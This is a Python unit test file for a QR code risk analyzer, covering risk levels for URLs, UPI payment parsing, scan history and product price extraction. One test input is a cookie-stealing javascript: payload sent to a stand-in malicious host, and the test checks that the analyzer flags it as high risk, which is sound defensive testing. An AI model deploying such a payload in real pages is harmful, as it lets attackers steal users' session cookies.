import json
import unittest
import sys
import uuid
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

from app import create_app
from services.qr_analyzer import analyze_qr_content, extract_product_from_qr


class QRAndRiskTestCase(unittest.TestCase):
    """Test suite for QR decoding analysis, explainable risk rules, product price extraction, and audit trail persistence."""

    def setUp(self):
        self.app = create_app()
        self.app.config["TESTING"] = True
        self.client = self.app.test_client()

        # Register isolated user
        suffix = uuid.uuid4().hex[:8]
        reg_res = self.client.post("/api/auth/register", json={
            "username": f"qr_user_{suffix}",
            "email": f"qr_user_{suffix}@example.com",
            "password": "Password123!",
            "currency": "INR"
        })
        self.token = json.loads(reg_res.data)["token"]
        self.headers = {"Authorization": f"Bearer {self.token}"}

    def test_01_explainable_risk_rules(self):
        """Verify transparent risk classifications (Low Risk, Suspicious, High Risk)."""
        # 1. Standard HTTPS URL -> Low Risk
        res1 = analyze_qr_content("https://store.example.com/item/123")
        self.assertEqual(res1["payload_format"], "URL")
        self.assertEqual(res1["risk_level"], "LOW")
        self.assertEqual(res1["risk_classification"], "Low Risk")
        self.assertIn("Connection uses secure HTTPS transport.", res1["risk_reasons"])

        # 2. Raw IP address URL -> High Risk
        res2 = analyze_qr_content("http://192.168.1.1/login-verify")
        self.assertEqual(res2["risk_level"], "HIGH")
        self.assertEqual(res2["risk_classification"], "High Risk")
        self.assertTrue(any("raw IP address" in r for r in res2["risk_reasons"]))

        # 3. Dangerous Scheme (javascript:) -> High Risk
        res3 = analyze_qr_content("javascript:fetch('https://malicious.com/steal?cookie='+document.cookie)")
        self.assertEqual(res3["risk_level"], "HIGH")
        self.assertEqual(res3["risk_classification"], "High Risk")
        self.assertTrue(any("Dangerous URI scheme" in r for r in res3["risk_reasons"]))

        # 4. Unencrypted HTTP -> Suspicious
        res4 = analyze_qr_content("http://insecure-portal.com/page")
        self.assertEqual(res4["risk_classification"], "Suspicious")

        # 5. Plain text -> Low Risk
        res5 = analyze_qr_content("PRODUCT-SERIAL-9923849")
        self.assertEqual(res5["payload_format"], "PLAIN_TEXT")
        self.assertEqual(res5["risk_classification"], "Low Risk")

    def test_02_qr_analyze_and_history_persistence(self):
        """Scanned QR records are analyzed and saved to user audit history."""
        # Post QR analysis request
        analyze_res = self.client.post("/api/qr/analyze", headers=self.headers, json={
            "raw_payload": "upi://pay?pa=freshmart@axis&pn=FreshMart&am=420.50"
        })
        self.assertEqual(analyze_res.status_code, 200)
        data = json.loads(analyze_res.data)
        self.assertIn("analysis", data)
        self.assertIsNotNone(data["analysis"]["record_id"])
        self.assertEqual(data["analysis"]["risk_classification"], "Low Risk")

        # Fetch history
        hist_res = self.client.get("/api/qr/history", headers=self.headers)
        self.assertEqual(hist_res.status_code, 200)
        history = json.loads(hist_res.data)["history"]
        self.assertTrue(len(history) >= 1)
        self.assertEqual(history[0]["raw_qr_payload"], "upi://pay?pa=freshmart@axis&pn=FreshMart&am=420.50")
        self.assertEqual(history[0]["parsed_merchant_name"], "FreshMart")
        self.assertEqual(history[0]["parsed_amount"], 420.50)

    def test_03_extract_product_from_qr(self):
        """Extract product price only when available; do not invent prices for non-price QRs."""
        # A. JSON QR payload
        json_qr = '{"name": "Wireless Headphones", "price": 1499.00}'
        p1 = extract_product_from_qr(json_qr)
        self.assertTrue(p1["has_product_info"])
        self.assertEqual(p1["extracted_price"], 1499.00)
        self.assertEqual(p1["product_name"], "Wireless Headphones")

        # B. URL query parameters
        url_qr = "https://shop.example.com/item/102?item=Cotton+Shirt&price=850.00"
        p2 = extract_product_from_qr(url_qr)
        self.assertTrue(p2["has_product_info"])
        self.assertEqual(p2["extracted_price"], 850.00)
        self.assertEqual(p2["product_name"], "Cotton Shirt")

        # C. UPI payment URI
        upi_qr = "upi://pay?pa=merchant@upi&pn=SuperMart&am=650.00"
        p3 = extract_product_from_qr(upi_qr)
        self.assertTrue(p3["has_product_info"])
        self.assertEqual(p3["extracted_price"], 650.00)
        self.assertEqual(p3["product_name"], "SuperMart")

        # D. Non-price QR (e.g. standard website or random text)
        plain_qr = "https://www.google.com"
        p4 = extract_product_from_qr(plain_qr)
        self.assertFalse(p4["has_product_info"])
        self.assertIsNone(p4["extracted_price"])
        self.assertIn("No product price detected", p4["confidence_note"])

        # E. API endpoint test
        res = self.client.post("/api/qr/extract-product", headers=self.headers, json={
            "raw_payload": json_qr
        })
        self.assertEqual(res.status_code, 200)
        data = json.loads(res.data)
        self.assertEqual(data["status"], "success")
        self.assertEqual(data["product_data"]["extracted_price"], 1499.00)


if __name__ == "__main__":
    unittest.main()
